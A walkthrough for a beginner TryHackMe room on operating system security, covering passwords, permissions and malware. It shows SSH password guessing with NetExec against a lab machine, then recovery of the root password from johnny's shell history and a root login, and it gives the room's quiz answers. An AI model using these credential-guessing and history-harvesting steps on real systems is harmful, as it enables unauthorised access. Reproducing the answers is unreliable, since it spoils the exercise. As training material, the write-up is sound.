# Operating System Security

- [Room information](#room-information)
- [Solution](#solution)
- [References](#references)

## Room information

```text
Type: Walkthrough
Difficulty: Easy
Tags: Linux
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Subscription type: Premium
Description:
This room introduces users to operating system security and demonstrates SSH authentication on Linux.
```

Room link: [https://tryhackme.com/room/operatingsystemsecurity](https://tryhackme.com/room/operatingsystemsecurity)  
Writeup author link: [Cajac](https://tryhackme.com/p/Cajac)

## Solution

### Task 1: Introduction to Operating System Security

Every day you use a smartphone or a laptop or almost any type of computer, you interact directly or indirectly with an operating system. Operating systems include MS Windows, macOS, iOS, Android, Chrome OS, and Linux. But what is an operating system? To define an operating system, we need to visit one computer term: hardware.

Computer hardware refers to all the computer parts and peripherals that you can touch with your hand. Hardware includes the screen, the keyboard, the printer, the USB flash memory, and the motherboard. As shown in the figure below, the motherboard contains many components, in particular, a central processing unit (CPU) and memory chips (RAM). Although not shown in the image below, the motherboard is usually connected to a storage device (HDD or SSD).

![Motherboard](Images/Motherboard.png)

The desktop board is the main part of a computer, and all the other pieces of hardware from keyboard and mouse to screen and printer connect to it. However, hardware components by themselves are useless if you want to run your favorite programs and applications. We need an Operating System to control and “drive” them.

![Software and Hardware](Images/Software_and_Hardware.png)

The Operating System (OS) is the layer sitting between the hardware and the applications and programs you are running. Example programs you would use daily might include a web browser, such as Firefox, Safari, and Chrome, and a messaging app, such as Signal, WhatsApp, and Telegram. All the programs and applications cannot run directly on the computer hardware; however, they run on top of the operating system. The operating system allows these programs to access the hardware according to specific rules.

Some operating systems are designed to run on laptops and personal desktops, such as MS Windows 11 and macOS. Other operating systems are designed specifically for smartphones, such as Android and iOS. There are also operating systems intended for servers; examples include [MS Windows Server 2022](https://www.microsoft.com/en-us/windows-server/), [IBM AIX](https://www.ibm.com/products/aix), and [Oracle Solaris](https://www.oracle.com/solaris). Finally, there are operating systems that you can use on a personal computer and server; one example is Linux. The image below shows the popularity of the different operating systems used to browse the Internet according to [Statcounter](https://gs.statcounter.com/os-market-share) based on the data collected during January 2022.

![OS Market Share](Images/OS_Market_Share.svg)

Your smartphone might be running Android or iOS, and you might have plenty of private data on it. Examples include:

1. Private conversations with your family and friends
2. Private photos with family and friends
3. Email client that you use for personal and work communications
4. Passwords saved in the web browser (or even in notes)
5. E-banking apps

The list of confidential and private data goes on. You don’t want someone you don’t trust to open your phone and go through your photos, conversations, and apps. Hence, you need to secure your phone and its operating system.

The same goes for your laptop or computer running MS Windows, macOS, or Linux. Your computer will most likely contain plenty of information such as:

1. Confidential files related to your work or university
2. Private personal files, such as a copy of your ID or passport
3. Email programs, such as MS Outlook and Mozilla Thunderbird
4. Passwords saved in web browsers and other apps
5. Copy of digital camera and smartphone photos

The list can get very long, depending on the type of user. And considering the nature of the saved data, you want to ensure that your data is secure. When we talk about security, we should think of protecting three things:

- Confidentiality: You want to ensure that secret and private files and information are only available to intended persons.
- Integrity: It is crucial that no one can tamper with the files stored on your system or while being transferred on the network.
- Availability: You want your laptop or smartphone to be available to use anytime you decide to use it.

![CIA Triad](Images/CIA_Triad.png)

In the next task, we will discuss common attacks against these security pillars.

---------------------------------------------------------------------------

#### Which of the following is not an operating system?

- AIX
- Android
- Chrome OS
- Solaris
- Thunderbird

Answer: `Thunderbird`

---------------------------------------------------------------------------

### Task 2: Common Examples of OS Security

As we mentioned in the previous task, security is concerned with attacks against:

- Confidentiality
- Integrity
- Availability

In this room, we will focus on three weaknesses targeted by malicious users:

1. Authentication and Weak Passwords
2. Weak File Permissions
3. Malicious Programs

#### Authentication and Weak Passwords

Authentication is the act of verifying your identity, be it a local or a remote system. Authentication can be achieved via three main ways:

- Something you **know**, such as a password or a PIN code.
- Something you **are**, such as a fingerprint.
- Something you **have**, such as a phone number via which you can receive an SMS message.

Since passwords are the most common form of authentication, they are also the most attacked. Many users tend to use easy-to-guess passwords or the same password on many websites. Moreover, some users rely on personal details such as date of birth and name of their pet, thinking that this is easy to remember and unknown to attackers. However, attackers are aware of this tendency among users.

The National Cyber Security Centre (NCSC) has published a list of the [100,000 most common passwords](https://www.ncsc.gov.uk/blog-post/passwords-passwords-everywhere). Let’s look at the top 20 passwords in the table below.

|Rank|Password|
|----|----|
|1|123456|
|2|123456789|
|3|qwerty|
|4|password|
|5|111111|
|6|12345678|
|7|abc123|
|8|1234567|
|9|password1|
|10|12345|
|11|1234567890|
|12|123123|
|13|000000|
|14|iloveyou|
|15|1234|
|16|1q2w3e4r5t|
|17|qwertyuiop|
|18|123|
|19|monkey|
|20|dragon|

We can see that 123, 1234, 12345, …, 123456789, and 1234567890 are on the list. Dictionary words such as password, iloveyou, monkey, and dragon are commonly used. Words not in the dictionary include qwerty, qwertyuiop, and 1q2w3e4r5t; these seemingly complex passwords are very predictable as they follow the keyboard layout.

In brief, if the attacker can guess the password of any of your online accounts, such as your email or social media account, they will be able to gain access to your private data. Therefore, it is vital that you choose complex passwords and use different passwords with different accounts.

A quick caution before the question below. None of these four choices is a password you should rely on. The question only asks which one does not appear on the top 20 list and is not a simple keyboard pattern. In real life, a good password is long, unique, and often a passphrase of several unrelated words, stored in a password manager. A word with some letters swapped for numbers, such as LearnM00r, can still be cracked quickly because attackers try those swaps first.

#### Weak File Permissions

Proper security dictates the principle of least privilege. In a work environment, you want any file accessible only by those who need to access it to get work done. On a personal level, if you are planning a trip with family or friends, you might want to share all the files related to the trip plan with those going on that trip; you don’t want to share such files publicly. That’s the principle of least privilege, or in simpler terms, “who can access what?”

Weak file permissions make it easy for the adversary to attack confidentiality and integrity. They can attack confidentiality as weak permissions allow them to access files they should not be able to access. Moreover, they can attack integrity as they might modify files that they should not be able to edit.

#### Access to Malicious Programs

The last example we will consider is the case of malicious programs. Depending on the type of malicious program, it can attack confidentiality, integrity, and availability.

![Trojan Horse](Images/Trojan_Horse.png)

Some types of malicious programs, such as Trojan horses, give the attacker access to your system. Consequently, the attacker would be able to read your files or even modify them.

Some types of malicious programs attack availability. One such example is ransomware. Ransomware is a malicious program that encrypts the user's files. Encryption makes the file(s) unreadable without knowing the encryption password; in other words, the files become gibberish without decryption (reversing the encryption). The attacker offers the user the ability to restore availability, i.e., regain access to their original files: they would give them the encryption password if the user is willing to pay the “ransom.”

---------------------------------------------------------------------------

#### Which of these four passwords is the hardest to guess based on the top 20 list above?

Hint: Refer to the list of top 20 passwords

- iloveyou
- 1q2w3e4r5t
- LearnM00r
- qwertyuiop

Answer: `LearnM00r`

---------------------------------------------------------------------------

### Task 3: Practical Example of OS Security

In one typical attack, the attacker seeks to gain access to a remote system. We can accomplish this attack by tricking the target into running a malicious file or by obtaining a username and a password. We will focus on the latter. After discovering a username, we will try to “guess” the password; furthermore, we will try to escalate our privileges to a system administrator. This account is called `root` on Android, Apple, and Linux systems. While, on MS Windows systems, this account is called `administrator`. The accounts `root` and `administrator` have complete unrestricted access to a system.

![Laptop and Passwords](Images/Laptop_and_Passwords.png)

In this task, we will try to hack into a Linux system. We assume that you have never used a Linux system before, and we will explain accordingly.

Start the AttackBox by clicking on the “Start AttackBox” button at the top left of the room. Start the attached machine by clicking on the green “Start Lab Machine” button at the top right of this task. It usually takes a minute or two to load fully. Once they are both ready, you should use the AttackBox, which should be taking the right half of your screen by now.

If you cannot see a terminal yet, look at the top of the room page. The blue Start AttackBox button sits at the top left, and the green Start Lab Machine button sits in this task at the top right. Press both, wait about two minutes, and the page splits in half: the room text stays on the left and the AttackBox desktop appears on the right. If the right half stays blank, press the split screen icon at the top of the page, or open the AttackBox in its own browser tab. Every command in this task goes into the terminal on the AttackBox. Sometimes a machine needs a second try, so if it is still blank after five minutes, terminate it and start it again.

![AttackBox 1](Images/AttackBox_1.png)

On the AttackBox, start the terminal by clicking on the terminal icon shown in the image above. You will be writing all the commands you need on the terminal shown below.

![AttackBox 2](Images/AttackBox_2.png)

We will cover the following Linux commands and explain them throughout this task.

- `whoami`
- `ssh USERNAME@10.81.135.216`
- `ls`
- `cat FILENAME`
- `history`

We were hired to check the security of a certain company. When we visited our client’s office, we noticed a sticky note with two words: `sammie` and `dragon` on one of the screens. Let’s see if `dragon` is Sammie’s password on the lab machine `10.81.135.216`. From the AttackBox’s terminal, we will try to log in to Sammie’s account by executing `ssh sammie@10.81.135.216`. The remote system will ask you to provide sammie’s password, `dragon`.

The first time we connect to a server over SSH, we will get a warning about the server’s authenticity and SSH key. We need to answer “Are you sure you want to continue connecting (yes/no)?” with yes.

Please note the following when entering the password over SSH. When you log in via SSH, you won't see that you are typing the password. In other words, **when you are typing the SSH password, you won't see stars, dots, or any indicator on the screen that the password is being typed**. However, the system still receives the password you are entering.

If a password seems to be rejected, work through this short checklist. First, make sure you typed the IP address with dots, for example 10.10.10.10, not dashes. Second, type the password slowly and press Enter once; you will not see any characters, and that is normal. Third, passwords are case sensitive, and symbols such as the exclamation mark need the Shift key. Fourth, click inside the terminal window before you type, since the keyboard only works when the terminal has focus. If you still get Permission denied, press Ctrl+C, run the ssh command again, and try once more.

The interaction on the AttackBox’s terminal is shown below.

```bash
user@AttackBox# ssh sammie@10.81.135.216
The authenticity of host '10.81.135.216 (10.81.135.216)' can't be established.
ECDSA key fingerprint is SHA256:IFP+sTfHTDm72Ta2zfK9XjKASr30+ya4ic/ApEIziio.
Are you sure you want to continue connecting (yes/no)? yes
Warning: Permanently added '10.81.135.216' (ECDSA) to the list of known hosts.
sammie@10.81.135.216's password: 
Welcome to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-100-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Tue  1 Mar 13:20:32 UTC 2022

  System load:  0.03              Processes:              216
  Usage of /:   51.8% of 6.53GB   Users logged in:        1
  Memory usage: 17%               IPv4 address for ens33: 10.81.135.216
  Swap usage:   0%

 * Super-optimized for small spaces - read how we shrank the memory
   footprint of MicroK8s to make it the smallest full K8s around.

   https://ubuntu.com/blog/microk8s-memory-optimisation

0 updates can be applied immediately.


Last login: Tue Mar  1 09:46:11 2022 from 10.81.135.216
```

Amazing! It worked! Let’s confirm that we are logged in as Sammie using the `whoami` (*who am I?*) command, which should return `sammie`.

To list the files in the current directory, we can use `ls`, short for *list*. This command will show all the files in the current directory unless they are hidden.

If you want to display the contents of any text file, you can use the command `cat FILENAME`, short for *concatenate*. This command will print the contents of the file on the screen.

In the terminal below, we see the usage of the four commands: `ssh`, `whoami`, `ls`, and `cat`. Please follow along from the AttackBox’s terminal.

```bash
user@AttackBox# ssh sammie@10.81.135.216
sammie@10.81.135.216's password:
Welcome to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-100-generic x86_64)

[...]

Last login: Tue Mar  1 14:45:53 2022 from 10.20.30.1
sammie@beginner-os-security:~$ whoami
sammie
sammie@beginner-os-security:~$ ls
country.txt  draft.md  icon.png  password.txt  profile.jpg
sammie@beginner-os-security:~$ cat draft.md 
# Operating System Security

Reusing passwords means that your password for other sites becomes exposed if one service is hacked.
sammie@beginner-os-security:~$
```

In our brief introduction to Linux, the last command that we will cover is `history`. This command prints the commands used by the user.

How would an attacker learn that other accounts exist? In a real engagement, names often come from a login screen, an email signature, a staff directory, or a conversation with the client. Once you are logged in as sammie, you can also list the home directory with `ls /home`, which shows one folder for each user account on the machine. For this exercise, we already know the two usernames from our visit to the client, so you can go straight to guessing their passwords.

We have learned about two other usernames that can access the attached machine. They are:

- `johnny`
- `linda`

We know that both of these users have little regard for cybersecurity best practices. We can use several ways to guess the passwords for these two users. Here we list two approaches:

- If you are **not** logged in as `sammie` or any other user, you can use `ssh johnny@10.81.135.216` and manually try one password after the next to see which password works for `johnny`.
- If you are logged in as `sammie` or any other user, you can use `su - johnny` and manually try one password after the next to see which password works for `johnny`.

---------------------------------------------------------------------------

Open the top 20 password table in Task 2 and take the first seven passwords. Log in as johnny with ssh johnny@10.81.135.216 and try them one at a time until one works.

#### Which password from those seven opens johnny's account?

Hint: The password is a combination of letters and digits and is among the top 7.

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Easy/Operating_System_Security]
└─$ export TARGET_IP=10.81.135.216

┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Easy/Operating_System_Security]
└─$ vi passwords.txt     

┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Easy/Operating_System_Security]
└─$ cat passwords.txt                                                          
123456
123456789
qwerty
password
111111
12345678
abc123


┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Easy/Operating_System_Security]
└─$ nxc ssh $TARGET_IP -u johnny -p passwords.txt   
/usr/lib/python3/dist-packages/anyio/from_thread.py:119: SyntaxWarning: 'return' in a 'finally' block
  return result
SSH         10.81.135.216   22     10.81.135.216    [*] SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.13
SSH         10.81.135.216   22     10.81.135.216    [-] johnny:123456
SSH         10.81.135.216   22     10.81.135.216    [-] johnny:123456789
SSH         10.81.135.216   22     10.81.135.216    [-] johnny:qwerty
SSH         10.81.135.216   22     10.81.135.216    [-] johnny:password
SSH         10.81.135.216   22     10.81.135.216    [-] johnny:111111
SSH         10.81.135.216   22     10.81.135.216    [-] johnny:12345678
SSH         10.81.135.216   22     10.81.135.216    [+] johnny:abc123  Linux - Shell access!
```

Answer: `abc123`

Once you are logged in as Johnny, use the command `history` to check the commands that Johnny has typed. We expect Johnny to have mistakenly typed the root password instead of a command.

#### What is the root password?

Hint: After you log in as johnny, type history and read the list from the top. One line is not a command at all, because johnny typed a password where a command should be. That line is the root password. It is case sensitive and ends with a special character, so copy it exactly.

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Easy/Operating_System_Security]
└─$ ssh johnny@$TARGET_IP         
johnny@10.81.135.216's password: 
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.15.0-138-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Wed 23 Dec 13:11:33 UTC 2026

  System load:  0.0               Processes:             106
  Usage of /:   53.1% of 6.50GB   Users logged in:       0
  Memory usage: 16%               IPv4 address for ens5: 10.81.135.216
  Swap usage:   0%

 * Strictly confined Kubernetes makes edge and IoT secure. Learn how MicroK8s
   just raised the bar for easy, resilient and secure K8s cluster deployment.

   https://ubuntu.com/engage/secure-kubernetes-at-the-edge

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Your Hardware Enablement Stack (HWE) is supported until April 2025.

Last login: Wed Mar  2 08:30:34 2022 from 10.20.30.1
johnny@ip-10-81-135-216:~$ history
    1  ls
    2  vi notes.txt
    3  mv notes.txt coffee.txt
    4  vi cheese.txt
    5  wget -c https://upload.wikimedia.org/wikipedia/commons/a/af/Tux.png
    6  ls
    7  su - root
    8  happyHack!NG
    9  su - root
   10  whoami
   11  ls
   12  cat coffee.txt 
   13  whoami
   14  pwd
   15  date
   16  exit
   17  history
johnny@ip-10-81-135-216:~$ 
```

Answer: `happyHack!NG`

While logged in as johnny, run `su - root` and enter the root password you found in the previous question. When your prompt changes to root, run `ls /root` to see the files, then `cat /root/flag.txt`.

#### What is the content of the file?

Hint: Run “su - root” then run “cat /root/flag.txt”

```bash
johnny@ip-10-81-135-216:~$ su -
Password: 
root@ip-10-81-135-216:~# whoami
root
root@ip-10-81-135-216:~# cat /root/flag.txt 
THM{<REDACTED>}
root@ip-10-81-135-216:~# 
```

Answer: `THM{<REDACTED>}`

---------------------------------------------------------------------------

For additional information, please see the references below.

## References

- [cat - Linux manual page](https://man7.org/linux/man-pages/man1/cat.1.html)
- [CIA triad - Wikipedia](https://en.wikipedia.org/wiki/Information_security#CIA_triad)
- [export - Linux manual page](https://www.man7.org/linux/man-pages/man1/export.1p.html)
- [history - Linux manual page](https://www.man7.org/linux/man-pages/man3/history.3.html)
- [Linux - Wikipedia](https://en.wikipedia.org/wiki/Linux)
- [ls - Linux manual page](https://man7.org/linux/man-pages/man1/ls.1.html)
- [Multi-factor authentication - Wikipedia](https://en.wikipedia.org/wiki/Multi-factor_authentication)
- [NetExec - GitHub](https://github.com/Pennyw0rth/NetExec)
- [NetExec - Kali Tools](https://www.kali.org/tools/netexec/)
- [NetExec - Wiki](https://www.netexec.wiki)
- [Secure Shell - Wikipedia](https://en.wikipedia.org/wiki/Secure_Shell)
- [ssh - Linux manual page](https://man7.org/linux/man-pages/man1/ssh.1.html)
- [su - Linux manual page](https://man7.org/linux/man-pages/man1/su.1.html)
- [vi - Linux manual page](https://man7.org/linux/man-pages/man1/vi.1p.html)
- [whoami - Linux manual page](https://man7.org/linux/man-pages/man1/whoami.1.html)
